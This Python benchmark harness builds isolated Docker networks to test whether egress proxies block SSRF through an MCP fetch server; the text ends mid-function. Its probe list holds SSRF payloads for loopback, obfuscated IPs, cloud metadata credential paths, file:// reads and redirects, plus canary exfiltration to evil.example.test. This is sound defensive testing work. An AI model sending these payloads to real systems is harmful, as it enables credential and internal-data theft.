"""Phase 4 L7 Egress Ablation orchestrator (`mcp-server-fetch-allow-private`).

Evaluates whether network-enforced L7 egress proxies close the `302`-redirect
SSRF gap (`FETCH-ADV-13/14/15/16`) across 6 arms:
  - `bare`
  - `mellyn-hardened`
  - `mellyn-hardened+squid`
  - `pipelock-hardened`
  - `pipelock-hardened+l7-parity`
  - `pipelock-hardened+l7-recommended`

Topology (Checklist Section A):
  - `rtab-l7-client` (`172.30.250.0/24`, `--internal`): SUT-only network in proxy arms.
  - `rtab-l7-egress` (`198.51.100.0/24`, `--internal`): TEST-NET-2 public/evil sink (`198.51.100.10`, `:443` + `:8080`).
  - `rtab-l7-private` (`10.250.250.0/24`, `--internal`): RFC 1918 private sink (`10.250.250.10`, `:8080` + `:443`).
  - `rtab-l7-meta` (`169.254.169.0/24`, `--internal`): Link-local metadata sink (`169.254.169.254`, `:80` + `:8443`).
  - Only the proxy container (with Option 1 netns loopback trap on `127.0.0.1:18080`) sits on both client and sink networks.
"""

from __future__ import annotations

import argparse
import json
import os
import secrets
import shutil
import subprocess
import sys
import time
import urllib.parse
from collections.abc import Sequence
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

BENCH_ROOT = Path(__file__).resolve().parents[1]
if str(BENCH_ROOT) not in sys.path:
    sys.path.insert(0, str(BENCH_ROOT))

from oracle.evidence import sha256_file, verify_evidence_dir, write_checksums  # noqa: E402
from wild_mcp.embargo import assert_outside_git_repo  # noqa: E402
from wild_mcp.pipelock_configs import RECORDER_DIR_PLACEHOLDER, SIGNING_KEY_PLACEHOLDER  # noqa: E402
from wild_mcp.probes import (  # noqa: E402
    _call_probe,
    _common_wire_probes,
    classify_probe_outcome,
    merge_sink_events,
    redact_canaries,
    redact_obj,
)
from wild_mcp.runner import (  # noqa: E402
    _check_zero_canary_leak,
    _docker,
    _docker_image_id,
    _exec_sut_probe,
    _git_provenance,
    _harness_file_sha256s,
    _http_request,
    _render_summary,
    _resolve_image,
    _sut_hostname,
    _wait_for_sink,
    _write_lf_text,
)
from wild_mcp.stats import analyze_phase4_run, build_public_commitment, load_run_bundle, render_phase4_markdown  # noqa: E402

L7_ARMS: tuple[str, ...] = (
    "bare",
    "mellyn-hardened",
    "mellyn-hardened+squid",
    "pipelock-hardened",
    "pipelock-hardened+l7-parity",
    "pipelock-hardened+l7-recommended",
)

CLIENT_NET = "rtab-l7-client"
CLIENT_SUBNET = "172.30.250.0/24"
EGRESS_NET = "rtab-l7-egress"
EGRESS_SUBNET = "198.51.100.0/24"
PRIVATE_NET = "rtab-l7-private"
PRIVATE_SUBNET = "10.250.250.0/24"
META_NET = "rtab-l7-meta"
META_SUBNET = "169.254.169.0/24"

PUBLIC_SINK_IP = "198.51.100.10"
PRIVATE_SINK_IP = "10.250.250.10"
META_SINK_IP = "169.254.169.254"

SQUID_CLIENT_IP = "172.30.250.2"
PL_PARITY_CLIENT_IP = "172.30.250.3"
PL_REC_CLIENT_IP = "172.30.250.4"

SINK_IMAGE = "rtab-wild-sink:local"
SQUID_IMAGE = "rtab-wild-egress-squid:v4-4d2da39"

PUB_ADMIN_PORT = 19280
PRIV_ADMIN_PORT = 19281
META_ADMIN_PORT = 19282

# Inline HTTP loopback trap server run inside each L7 proxy network namespace (Option 1, A2).
_PROXY_TRAP_SCRIPT = r"""
import json, os, sys, threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

CANARY = os.environ["TRAP_CANARY"]
HITS = []
LOCK = threading.Lock()

class H(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def log_message(self, *a): return
    def _send(self, code, ct, body):
        b = body if isinstance(body, bytes) else body.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", ct)
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        self.wfile.write(b)
    def do_GET(self):
        if self.path == "/robots.txt":
            return self._send(200, "text/plain", "User-agent: *\nAllow: /\n")
        if self.path == "/__trap_admin/events":
            with LOCK:
                return self._send(200, "application/json", json.dumps({"hits": list(HITS)}))
        if self.path == "/__trap_admin/reset":
            with LOCK:
                HITS.clear()
            return self._send(200, "application/json", '{"reset":true}')
        with LOCK:
            HITS.append({"method": "GET", "path": self.path})
        if self.path == "/loopback-secret":
            return self._send(200, "text/plain", f"loopback-secret={CANARY}\n")
        return self._send(200, "text/plain", "loopback-ok\n")

srv = ThreadingHTTPServer(("127.0.0.1", 18080), H)
srv.serve_forever()
"""


def build_l7_fetch_probes(tools: list[dict[str, Any]], canaries: dict[str, str]) -> list[dict[str, Any]]:
    """Build L7 fetch probes targeting :443 allowlisted HTTPS sink, RFC1918 sink, metadata sink, and loopback trap."""
    probes = _common_wire_probes(tools, canaries)
    has_fetch = any(isinstance(t, dict) and t.get("name") == "fetch" for t in tools)
    skip = None if has_fetch else "fetch tool not exposed"

    def _f(pid: str, kind: str, cat: str, title: str, url: str, **kw: Any) -> dict[str, Any]:
        return _call_probe(
            probe_id=pid,
            kind=kind,
            category=cat,
            title=title,
            tool_name="fetch",
            arguments={"url": url},
            skip_reason=skip,
            scoring_category=("benign" if kind == "benign" else "semantic_attack"),
            probe_pack="l7_ablation",
            **kw,
        )

    ws_q = urllib.parse.quote(canaries["ws_env"], safe="")
    probes.extend(
        [
            _f("FETCH-BEN-01", "benign", "benign_fetch", "Fetch allowlisted HTTPS /benign (:443)", "https://docs.example.test/benign"),
            _f("FETCH-ADV-01", "adversarial", "plaintext_http", "Plaintext HTTP to allowlisted host", "http://docs.example.test:8080/benign", expect_no_sink_hit=True),
            _f("FETCH-ADV-02", "adversarial", "unlisted_domain", "HTTPS fetch to unlisted evil.example.test (:443)", "https://evil.example.test/exfil", expect_no_sink_hit=True),
            _f("FETCH-ADV-03", "adversarial", "ssrf_internal", "Fetch RFC1918 private sink 10.250.250.10:8080", f"http://{PRIVATE_SINK_IP}:8080/internal-secret", canary_watch=["private_sink"], expect_no_sink_hit=True),
            _f("FETCH-ADV-04", "adversarial", "ssrf_loopback", "Loopback IPv4 127.0.0.1:18080", "http://127.0.0.1:18080/loopback-secret", canary_watch=["loopback", "loopback_proxy"], expect_no_loopback_hit=True),
            _f("FETCH-ADV-05", "adversarial", "ssrf_loopback", "Loopback localhost:18080", "http://localhost:18080/loopback-secret", canary_watch=["loopback", "loopback_proxy"], expect_no_loopback_hit=True),
            _f("FETCH-ADV-06", "adversarial", "ssrf_loopback", "Loopback IPv6 [::1]:18080", "http://[::1]:18080/loopback-secret", canary_watch=["loopback", "loopback_proxy"], expect_no_loopback_hit=True),
            _f("FETCH-ADV-07", "adversarial", "ssrf_loopback", "IPv4-mapped IPv6 [::ffff:127.0.0.1]:18080", "http://[::ffff:127.0.0.1]:18080/loopback-secret", canary_watch=["loopback", "loopback_proxy"], expect_no_loopback_hit=True),
            _f("FETCH-ADV-08", "adversarial", "ssrf_loopback", "Unspecified 0.0.0.0:18080", "http://0.0.0.0:18080/loopback-secret", canary_watch=["loopback", "loopback_proxy"], expect_no_loopback_hit=True),
            _f("FETCH-ADV-09", "adversarial", "ssrf_loopback_obfuscated", "Decimal IPv4 2130706433:18080", "http://2130706433:18080/loopback-secret", canary_watch=["loopback", "loopback_proxy"], expect_no_loopback_hit=True),
            _f("FETCH-ADV-10", "adversarial", "ssrf_loopback_obfuscated", "Hex IPv4 0x7f000001:18080", "http://0x7f000001:18080/loopback-secret", canary_watch=["loopback", "loopback_proxy"], expect_no_loopback_hit=True),
            _f("FETCH-ADV-11", "adversarial", "ssrf_metadata", "Cloud metadata 169.254.169.254", f"http://{META_SINK_IP}/latest/meta-data/iam/security-credentials/", canary_watch=["meta_sink"], expect_no_sink_hit=True),
            _f("FETCH-ADV-12", "adversarial", "scheme_file", "file:// scheme local read", "file:///tmp/rtab-trial/secrets/outside.txt", bucket_if_exploited="A_CANDIDATE", canary_watch=["outside"]),
            _f("FETCH-ADV-13", "adversarial", "redirect_ssrf", "302 redirect from allowlisted HTTPS to RFC1918 private HTTP", "https://docs.example.test/redirect-to-internal", canary_watch=["private_sink"]),
            _f("FETCH-ADV-14", "adversarial", "redirect_ssrf", "302 redirect from allowlisted HTTPS to loopback", "https://docs.example.test/redirect-to-loopback", canary_watch=["loopback", "loopback_proxy"], expect_no_loopback_hit=True),
            _f("FETCH-ADV-15", "adversarial", "redirect_ssrf", "302 redirect from allowlisted HTTPS to metadata IP", "https://docs.example.test/redirect-to-metadata", canary_watch=["meta_sink"]),
            _f("FETCH-ADV-16", "adversarial", "redirect_ssrf", "302 redirect from allowlisted HTTPS to unlisted HTTPS", "https://docs.example.test/redirect-to-evil"),
            _f("FETCH-ADV-17", "adversarial", "redirect_ssrf", "302 redirect from allowlisted HTTPS to file://", "https://docs.example.test/redirect-to-file", canary_watch=["outside"]),
            _f("FETCH-ADV-18", "adversarial", "userinfo_bypass", "Userinfo authority confusion docs@evil", "https://docs.example.test@evil.example.test/exfil", expect_no_sink_hit=True),
            _f("FETCH-ADV-19", "adversarial", "canary_exfil", "Query canary exfil to unlisted domain", f"https://evil.example.test/exfil?d={ws_q}", canary_watch=["ws_env"], expect_no_sink_hit=True),
            _f("FETCH-ADV-20", "adversarial", "canary_exfil", "Query canary exfil to allowlisted domain", f"https://docs.example.test/exfil?d={ws_q}", canary_watch=["ws_env"], expect_no_sink_hit=True),
            _f("FETCH-ADV-21", "adversarial", "ssrf_internal_dns", "DNS-to-RFC1918 private host rtab-l7-private:8080", "http://rtab-l7-private:8080/internal-secret", canary_watch=["private_sink"], expect_no_sink_hit=True),
        ]
    )
    return probes


def merge_l7_loopback_hits(
    classification: dict[str, Any],
    *,
    probe: dict[str, Any],
    trap_hits: list[dict[str, str]],
) -> dict[str, Any]:
    """Ensure hits against a proxy netns Option-1 loopback trap fail closed as EXPLOIT_EFFECT (A2/A5)."""
    out = dict(classification)
    if not trap_hits or probe.get("skip_reason"):
        return out
    out["proxy_loopback_hit_count"] = len(trap_hits)
    out["loopback_hit_count"] = int(out.get("loopback_hit_count", 0)) + len(trap_hits)
    if probe["kind"] == "adversarial" and (
        probe.get("expect_no_loopback_hit") or probe["category"] == "redirect_ssrf"
    ):
        out["outcome"] = "EXPLOIT_EFFECT"
        out["triage_hint"] = probe.get("bucket_if_exploited", "B_CANDIDATE")
        out["attribution_source"] = "none"
        out["block_mechanism"] = "exploit_effect"
    return out


def merge_l7_proxy_attribution(
    classification: dict[str, Any],
    *,
    probe: dict[str, Any],
    arm: str,
    squid_log_lines: Sequence[str] = (),
    pipelock_proxy_events: Sequence[dict[str, Any]] = (),
) -> dict[str, Any]:
    """Attribute L7 proxy denials without ever downgrading a verified exploit effect (Checklist A5)."""
    out = dict(classification)
    if probe.get("skip_reason") or probe.get("kind") != "adversarial":
        return out
    if out.get("outcome") == "EXPLOIT_EFFECT":
        return out
    if out.get("outcome") not in ("DOWNSTREAM_ERROR", "SERVER_ERROR", "TIMEOUT_OR_NO_REPLY"):
        return out

    if arm == "mellyn-hardened+squid":
        if any(("TCP_DENIED" in ln or "NONE_NONE/403" in ln or "/403 " in ln) for ln in squid_log_lines):
            out["outcome"] = "BLOCKED_DENY"
            out["triage_hint"] = "C_MELLYN_BLOCKED"
            out["attribution_source"] = "mellyn_squid_l7"
            out["block_mechanism"] = "squid_l7_deny"
    elif arm in ("pipelock-hardened+l7-parity", "pipelock-hardened+l7-recommended"):
        block_verdicts = {"block", "deny", "blocked", "denied"}
        pl_blocked = False
        for ev in pipelock_proxy_events:
            if not isinstance(ev, dict):
                continue
            candidates: list[Any] = [ev.get("verdict")]
            det = ev.get("detail")
            if isinstance(det, dict):
                pl = det.get("payload")
                if isinstance(pl, dict):
                    candidates.append(pl.get("verdict"))
                ar = det.get("action_record")
                if isinstance(ar, dict):
                    candidates.append(ar.get("verdict"))
            if any(isinstance(v, str) and v.strip().lower() in block_verdicts for v in candidates):
                pl_blocked = True
                break
        if pl_blocked:
            out["outcome"] = "BLOCKED_DENY"
            out["triage_hint"] = "C_PIPELOCK_BLOCKED"
            out["attribution_source"] = "pipelock_l7"
            out["block_mechanism"] = (
                "pipelock_l7_tls_mitm_deny" if arm.endswith("recommended") else "pipelock_l7_deny"
            )
    return out


def _ensure_l7_network(name: str, subnet: str) -> None:
    insp = _docker("network", "inspect", name, check=False)
    if insp.returncode != 0:
        _docker("network", "create", "--internal", "--subnet", subnet, name, check=True)


def _proxy_trap_exec(netns_container: str, route: str) -> dict[str, Any]:
    proc = _docker(
        "exec",
        netns_container,
        "python",
        "-c",
        f"import urllib.request; print(urllib.request.urlopen('http://127.0.0.1:18080{route}', timeout=3).read().decode())",
        check=True,
    )
    return json.loads(proc.stdout)


def _pipelock_l7_yaml(
    *,
    intercept_tls: bool,
    ca_pem_container: str = "",
    ca_key_container: str = "",
    canaries: dict[str, str],
    recorder_dir_container: str,
    signing_key_container: str,
) -> str:
    canary_lines = ["canary_tokens:", f"  enabled: {'true' if intercept_tls else 'false'}"]
    if intercept_tls:
        canary_lines.append("  tokens:")
        for k, v in sorted(canaries.items()):
            if v:
                canary_lines.append(f"    - name: {json.dumps(f'rtab_{k}')}")
                canary_lines.append(f"      value: {json.dumps(v)}")
    else:
        canary_lines.append("  tokens: []")

    lines = [
        "version: 1",
        "mode: strict",
        "api_allowlist:",
        '  - "docs.example.test"',
        "fetch_proxy:",
        '  listen: "0.0.0.0:8888"',
        "forward_proxy:",
        "  enabled: true",
        "  max_tunnel_seconds: 60",
        "  idle_timeout_seconds: 15",
        "  sni_verification: true",
        "  sni_require_tls: true",
        "internal:",
        '  - "0.0.0.0/8"',
        '  - "127.0.0.0/8"',
        '  - "10.0.0.0/8"',
        '  - "172.16.0.0/12"',
        '  - "192.168.0.0/16"',
        '  - "169.254.0.0/16"',
        '  - "100.64.0.0/10"',
        '  - "::1/128"',
        '  - "fc00::/7"',
        '  - "fe80::/10"',
        '  - "224.0.0.0/4"',
        '  - "ff00::/8"',
        "tls_interception:",
        f"  enabled: {'true' if intercept_tls else 'false'}",
        f"  ca_cert: {json.dumps(ca_pem_container)}",
        f"  ca_key: {json.dumps(ca_key_container)}",
        "  passthrough_domains: []",
        "  cert_ttl: 24h",
        "  cert_cache_size: 1000",
        "  max_response_bytes: 5242880",
        "request_body_scanning:",
        f"  enabled: {'true' if intercept_tls else 'false'}",
        "  action: block",
        "  content_entropy_enabled: false",
        "  content_entropy_action: block",
        "response_scanning:",
        f"  enabled: {'true' if intercept_tls else 'false'}",
        "  action: block",
        "  include_defaults: true",
        "dlp:",
        "  scan_env: true",
        "  include_defaults: true",
        *canary_lines,
        "logging:",
        "  format: json",
        "  output: stdout",
        "  include_allowed: true",
        "  include_blocked: true",
        "flight_recorder:",
        "  enabled: true",
        "  require_receipts: false",
        "  redact: true",
        "  sign_checkpoints: true",
        f"  dir: {json.dumps(recorder_dir_container)}",
        f"  signing_key_path: {json.dumps(signing_key_container)}",
        "",
    ]
    return "\n".join(lines)


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="RTAB Phase 4 L7 Egress Ablation Runner")
    parser.add_argument("--arms", default=",".join(L7_ARMS), help="Comma-separated L7 arms")
    parser.add_argument("--image-tag", default="v4-4d2da39", help="Docker image tag (default: v4-4d2da39)")
    parser.add_argument("--mellyn-sha", default="4d2da39", help="Expected Mellyn commit SHA prefix")
    parser.add_argument("--allow-dirty", action="store_true", help="Allow dirty RTAB working tree")
    parser.add_argument("--output-dir", default=os.environ.get("RTAB_EMBARGO_DIR", ""), help="External embargo directory")
    parser.add_argument("--run-id", default=f"l7-ablation-{datetime.now(UTC).strftime('%Y%m%dT%H%M%SZ')}")
    parser.add_argument("--manifest", type=Path, default=BENCH_ROOT / "manifests" / "wild_mcp_cohort_v1.json")
    args = parser.parse_args(argv)

    rtab_git = _git_provenance(BENCH_ROOT)
    if rtab_git.get("dirty") is not False and not args.allow_dirty:
        raise RuntimeError("RTAB repository has uncommitted changes; commit first or pass --allow-dirty.")

    embargo_root = assert_outside_git_repo(args.output_dir, forbidden_roots=[BENCH_ROOT, BENCH_ROOT.parent / "V1"])
    manifest = json.loads(args.manifest.read_text(encoding="utf-8"))
    srv = next(s for s in manifest["servers"] if s["slug"] == "mcp-server-fetch-allow-private")
    arms = [a.strip() for a in args.arms.split(",") if a.strip()]
    unknown = [a for a in arms if a not in L7_ARMS]
    if unknown:
        raise ValueError(f"Unknown L7 arm(s): {unknown}")

    slug = srv["slug"]
    sut_image = _resolve_image(srv["docker_image"], args.image_tag)
    sink_image = _resolve_image(SINK_IMAGE, args.image_tag)

    run_dir = embargo_root / "runs" / args.run_id
    raw_dir = run_dir / "raw_trials"
    audits_dir = run_dir / "audits"
    configs_dir = run_dir / "configs"
    runtime_dir = run_dir / "_runtime"
    for d in (raw_dir, audits_dir, configs_dir, runtime_dir):
        d.mkdir(parents=True, exist_ok=True)

    canaries = {
        "ws_env": f"RTAB_CANARY_WS_{secrets.token_hex(12)}",
        "outside": f"RTAB_CANARY_OUTSIDE_{secrets.token_hex(12)}",
        "prefix": f"RTAB_CANARY_PREFIX_{secrets.token_hex(12)}",
        "env": f"RTAB_CANARY_ENV_{secrets.token_hex(12)}",
        "meta": f"RTAB_CANARY_META_{secrets.token_hex(12)}",
        "private_sink": f"RTAB_CANARY_PRIVSINK_{secrets.token_hex(12)}",
        "meta_sink": f"RTAB_CANARY_METASINK_{secrets.token_hex(12)}",
        "loopback": f"RTAB_CANARY_LOOPBACK_{secrets.token_hex(12)}",
        "loopback_proxy": f"RTAB_CANARY_LBPROXY_{secrets.token_hex(12)}",
        "db": f"RTAB_CANARY_DB_{secrets.token_hex(12)}",
    }
    admin_token = secrets.token_urlsafe(24)

    for net, sub in ((CLIENT_NET, CLIENT_SUBNET), (EGRESS_NET, EGRESS_SUBNET), (PRIVATE_NET, PRIVATE_SUBNET), (META_NET, META_SUBNET)):
        _ensure_l7_network(net, sub)

    pub_sink_name = f"rtab-l7-pub-{args.run_id}"
    priv_sink_name = f"rtab-l7-priv-{args.run_id}"
    meta_sink_name = f"rtab-l7-meta-{args.run_id}"
    active_containers: list[str] = []

    try:
        # 1. Start 3 isolated sinks (public :443/:8080, RFC1918 :8080, link-local metadata :80)
        _docker(
            "run", "-d", "--rm", "--name", pub_sink_name,
            "--cap-drop=ALL", "--security-opt=no-new-privileges:true",
            "--sysctl", "net.ipv4.ip_unprivileged_port_start=443",
            "-p", f"127.0.0.1:{PUB_ADMIN_PORT}:8080",
            "-e", f"SINK_ADMIN_TOKEN={admin_token}",
            "-e", f"SINK_META_CANARY={canaries['meta']}",
            "-e", f"SINK_WATCH_CANARIES={json.dumps(canaries)}",
            "-e", "SINK_HTTPS_PORT=443",
            "-e", f"SINK_REDIRECT_INTERNAL_URL=http://{PRIVATE_SINK_IP}:8080/internal-secret",
            "-e", "SINK_REDIRECT_EVIL_URL=https://evil.example.test/exfil",
            "-e", f"SINK_REDIRECT_METADATA_URL=http://{META_SINK_IP}/latest/meta-data/",
            sink_image, check=True,
        )
        active_containers.append(pub_sink_name)
        _docker(
            "network", "connect", "--ip", PUBLIC_SINK_IP,
            "--alias", "docs.example.test", "--alias", "evil.example.test", "--alias", "rtab-wild-sink",
            EGRESS_NET, pub_sink_name, check=True,
        )

        _docker(
            "run", "-d", "--rm", "--name", priv_sink_name,
            "--cap-drop=ALL", "--security-opt=no-new-privileges:true",
            "--sysctl", "net.ipv4.ip_unprivileged_port_start=443",
            "-p", f"127.0.0.1:{PRIV_ADMIN_PORT}:8080",
            "-e", f"SINK_ADMIN_TOKEN={admin_token}",
            "-e", f"SINK_META_CANARY={canaries['private_sink']}",
            "-e", f"SINK_WATCH_CANARIES={json.dumps(canaries)}",
            "-e", "SINK_HTTPS_PORT=443",
            sink_image, check=True,
        )
        active_containers.append(priv_sink_name)
        _docker("network", "connect", "--ip", PRIVATE_SINK_IP, "--alias", "rtab-l7-private", PRIVATE_NET, priv_sink_name, check=True)

        _docker(
            "run", "-d", "--rm", "--name", meta_sink_name,
            "--cap-drop=ALL", "--security-opt=no-new-privileges:true",
            "--sysctl", "net.ipv4.ip_unprivileged_port_start=80",
            "-p", f"127.0.0.1:{META_ADMIN_PORT}:80",
            "-e", f"SINK_ADMIN_TOKEN={admin_token}",
            "-e", f"SINK_META_CANARY={canaries['meta_sink']}",
            "-e", f"SINK_WATCH_CANARIES={json.dumps(canaries)}",
            "-e", "SINK_HTTP_PORT=80",
            "-e", "SINK_HTTPS_PORT=8443",
            sink_image, check=True,
        )
        active_containers.append(meta_sink_name)
        _docker("network", "connect", "--ip", META_SINK_IP, META_NET, meta_sink_name, check=True)

        for port in (PUB_ADMIN_PORT, PRIV_ADMIN_PORT, META_ADMIN_PORT):
            _wait_for_sink(f"http://127.0.0.1:{port}")

        ca_bytes = _http_request(f"http://127.0.0.1:{PUB_ADMIN_PORT}/admin/ca.crt", headers={"X-Sink-Admin-Token": admin_token})
        ca_cert_host = runtime_dir / "rtab-ca.crt"
        ca_cert_host.write_bytes(ca_bytes)

        # 2. Pre-flight bypass check from rtab-l7-client (Checklist A1 — fail closed if any direct route works).
        preflight_py = (
            "import json, socket\n"
            "res = {}\n"
            "for label, ip, port in [('public_443','198.51.100.10',443),('public_8080','198.51.100.10',8080),('private_8080','10.250.250.10',8080),('meta_80','169.254.169.254',80)]:\n"
            "  s = socket.socket(); s.settimeout(1.5)\n"
            "  try:\n"
            "    s.connect((ip, port)); res[label] = {'reachable': True}\n"
            "  except OSError as e:\n"
            "    res[label] = {'reachable': False, 'errno': e.errno, 'msg': str(e)}\n"
            "  finally:\n"
            "    s.close()\n"
            "print(json.dumps(res))\n"
        )
        pf_proc = _docker("run", "--rm", "--network", CLIENT_NET, sut_image, "python", "-c", preflight_py, check=True)
        preflight_report = json.loads(pf_proc.stdout)
        _write_lf_text(run_dir / "preflight_bypass_check.json", json.dumps(preflight_report, indent=2) + "\n")
        if any(v.get("reachable") for v in preflight_report.values()):
            raise RuntimeError(f"L7 preflight bypass check FAILED (direct sink reachable from client net): {preflight_report}")

        # 3. Pipelock signing + TLS MITM CAs + Squid config generation.
        pl_keys_host = runtime_dir / "pipelock_keys"
        pl_keys_host.mkdir(parents=True, exist_ok=True)
        _docker(
            "run", "--rm", "--user", "10001:10001", "-v", f"{pl_keys_host}:/tmp/rtab-keys",
            "--entrypoint", "sh", sut_image, "-c",
            "pipelock signing key generate --purpose receipt-signing --out /tmp/k.key && "
            "pipelock signing pubkey --key-file /tmp/k.key --out /tmp/k.pub && "
            "pipelock tls init --out /tmp/rtab-keys/tls && "
            "cp /tmp/k.key /tmp/rtab-keys/signing.key && cp /tmp/k.pub /tmp/rtab-keys/signing.key.pub",
            check=True,
        )
        shutil.copy2(pl_keys_host / "signing.key.pub", audits_dir / "pipelock_signing.key.pub")
        bundled_ca_host = runtime_dir / "bundled-ca.crt"
        bundled_ca_host.write_text(
            ca_cert_host.read_text(encoding="utf-8") + "\n" + (pl_keys_host / "tls" / "ca.pem").read_text(encoding="utf-8"),
            encoding="utf-8",
        )

        # Discovery for base configs
        io_dir = runtime_dir / f"{slug}_io"
        (io_dir / "configs").mkdir(parents=True, exist_ok=True)
        (io_dir / "audits").mkdir(parents=True, exist_ok=True)
        (io_dir / "_keys").mkdir(parents=True, exist_ok=True)
        shutil.copy2(pl_keys_host / "signing.key", io_dir / "_keys" / "signing.key")
        shutil.copy2(pl_keys_host / "signing.key.pub", io_dir / "_keys" / "signing.key.pub")

        disc_job = {
            "slug": slug,
            "preset": srv.get("mellyn_preset"),
            "arms": ["bare", "mellyn-hardened", "pipelock-hardened"],
            "server_cmd": srv["server_cmd"],
            "allow_env": srv.get("allow_env", []),
            "extra_env": srv.get("extra_env", {}),
            "canaries": canaries,
            "config_dir": "/tmp/rtab-io/configs",
            "pipelock_keys_dir": "/tmp/rtab-io/_keys",
        }
        (io_dir / "job_discover.json").write_text(json.dumps(disc_job), encoding="utf-8")
        disc_proc = _docker(
            "run", "--rm", "--user", "10001:10001", "--network", "none",
            "-v", f"{io_dir}:/tmp/rtab-io", sut_image,
            "python", "-m", "wild_mcp.trial_entrypoint", "--mode", "discover", "/tmp/rtab-io/job_discover.json",
            check=True,
        )
        disc_out = json.loads(disc_proc.stdout)
        discoveries = {slug: disc_out}

        # Render unmodified Mellyn Squid config from discovered hardened TOML
        squid_conf_host = configs_dir / "l7_squid.conf"
        squid_gen = _docker(
            "run", "--rm", "--user", "10001:10001", "--network", "none",
            "-v", f"{io_dir}:/tmp/rtab-io", "-v", f"{configs_dir}:/tmp/rtab-cfgs",
            sut_image, "python", "-m", "mellyn.egress_proxy",
            "--policy", f"/tmp/rtab-io/configs/{slug}.mellyn-hardened.toml",
            "--client-cidr", CLIENT_SUBNET,
            "--output", "/tmp/rtab-cfgs/l7_squid.conf",
            check=True,
        )
        squid_conf_sha256 = sha256_file(squid_conf_host)

        probes = build_l7_fetch_probes(disc_out.get("tools", []), canaries)
        all_records: list[dict[str, Any]] = []
        redacted_child_envs: dict[str, Any] = {}
        proxy_receipt_verdicts: dict[str, Any] = {}

        # 4. Run each L7 arm cleanly
        for arm in arms:
            arm_results: list[dict[str, Any]] = []
            trap_netns: str | None = None
            proxy_cname: str | None = None
            pl_sidecar_rec: Path | None = None
            pl_sidecar_cfg: Path | None = None
            squid_access_log: list[str] = []

            is_squid = arm == "mellyn-hardened+squid"
            is_pl_l7 = arm in ("pipelock-hardened+l7-parity", "pipelock-hardened+l7-recommended")
            is_proxy_arm = is_squid or is_pl_l7

            if is_squid:
                trap_netns = f"rtab-l7-squid-net-{args.run_id}"
                proxy_cname = f"rtab-l7-squid-{args.run_id}"
                proxy_ip = SQUID_CLIENT_IP
            elif arm == "pipelock-hardened+l7-parity":
                trap_netns = f"rtab-l7-plp-net-{args.run_id}"
                proxy_cname = f"rtab-l7-plp-{args.run_id}"
                proxy_ip = PL_PARITY_CLIENT_IP
            elif arm == "pipelock-hardened+l7-recommended":
                trap_netns = f"rtab-l7-plr-net-{args.run_id}"
                proxy_cname = f"rtab-l7-plr-{args.run_id}"
                proxy_ip = PL_REC_CLIENT_IP
            else:
                proxy_ip = ""

            if is_proxy_arm and trap_netns and proxy_cname:
                _docker(
                    "run", "-d", "--rm", "--name", trap_netns,
                    "--network", CLIENT_NET, "--ip", proxy_ip,
                    "--add-host", f"docs.example.test:{PUBLIC_SINK_IP}",
                    "--add-host", f"evil.example.test:{PUBLIC_SINK_IP}",
                    "--add-host", f"rtab-wild-sink:{PUBLIC_SINK_IP}",
                    "--add-host", f"rtab-l7-private:{PRIVATE_SINK_IP}",
                    "-e", f"TRAP_CANARY={canaries['loopback_proxy']}",
                    sut_image, "python", "-c", _PROXY_TRAP_SCRIPT, check=True,
                )
                active_containers.append(trap_netns)
                _docker("network", "connect", "--ip", "198.51.100.2" if is_squid else ("198.51.100.3" if arm.endswith("parity") else "198.51.100.4"), EGRESS_NET, trap_netns, check=True)
                _docker("network", "connect", "--ip", "10.250.250.2" if is_squid else ("10.250.250.3" if arm.endswith("parity") else "10.250.250.4"), PRIVATE_NET, trap_netns, check=True)
                _docker("network", "connect", "--ip", "169.254.169.2" if is_squid else ("169.254.169.3" if arm.endswith("parity") else "169.254.169.4"), META_NET, trap_netns, check=True)

                if is_squid:
                    _docker(
                        "run", "-d", "--rm", "--name", proxy_cname,
                        "--network", f"container:{trap_netns}",
                        "--read-only", "--cap-drop=ALL", "--security-opt=no-new-privileges:true",
                        "-v", f"{squid_conf_host}:/etc/squid/squid.conf:ro",
                        "--tmpfs", "/tmp:noexec,nosuid,size=32m,uid=13,gid=13",
                        "--tmpfs", "/var/spool/squid:noexec,nosuid,size=32m,uid=13,gid=13",
                        "--tmpfs", "/var/log/squid:noexec,nosuid,size=32m,uid=13,gid=13",
                        SQUID_IMAGE, check=True,
                    )
                    active_containers.append(proxy_cname)
                else:
                    intercept = arm.endswith("recommended")
                    pl_sidecar_dir = runtime_dir / f"pl_sidecar_{arm.replace('+', '_')}"
                    pl_sidecar_rec = pl_sidecar_dir / "rec"
                    pl_sidecar_rec.mkdir(parents=True, exist_ok=True)
                    pl_sidecar_cfg = pl_sidecar_dir / "proxy.yaml"
                    yaml_txt = _pipelock_l7_yaml(
                        intercept_tls=intercept,
                        ca_pem_container="/tmp/pl-keys/tls/ca.pem" if intercept else "",
                        ca_key_container="/tmp/pl-keys/tls/ca-key.pem" if intercept else "",
                        canaries=canaries,
                        recorder_dir_container="/tmp/pl-rec",
                        signing_key_container="/tmp/pl-keys/signing.key",
                    )
                    _write_lf_text(configs_dir / f"l7_{arm.replace('+', '_')}.yaml", redact_canaries(yaml_txt, canaries))
                    _write_lf_text(pl_sidecar_cfg, yaml_txt)
                    _docker(
                        "run", "-d", "--rm", "--name", proxy_cname,
                        "--user", "10001:10001", "--network", f"container:{trap_netns}",
                        "--cap-drop=ALL", "--security-opt=no-new-privileges:true",
                        "-v", f"{pl_sidecar_cfg}:/tmp/proxy.yaml:ro",
                        "-v", f"{pl_sidecar_rec}:/tmp/pl-rec",
                        "-v", f"{pl_keys_host}:/tmp/pl-keys:ro",
                        "-v", f"{ca_cert_host}:/etc/rtab-ca.crt:ro",
                        "-e", "SSL_CERT_FILE=/etc/rtab-ca.crt",
                        "--entrypoint", "pipelock",
                        sut_image, "run", "--config", "/tmp/proxy.yaml", check=True,
                    )
                    active_containers.append(proxy_cname)
                time.sleep(1.5)

            sut_name = f"rtab-l7-sut-{arm.replace('+', '-')}-{args.run_id}"
            sut_cmd = ["run", "-d", "--rm", "--name", sut_name, "--user", "10001:10001", "--cap-drop=ALL", "--security-opt=no-new-privileges:true"]
            if is_proxy_arm:
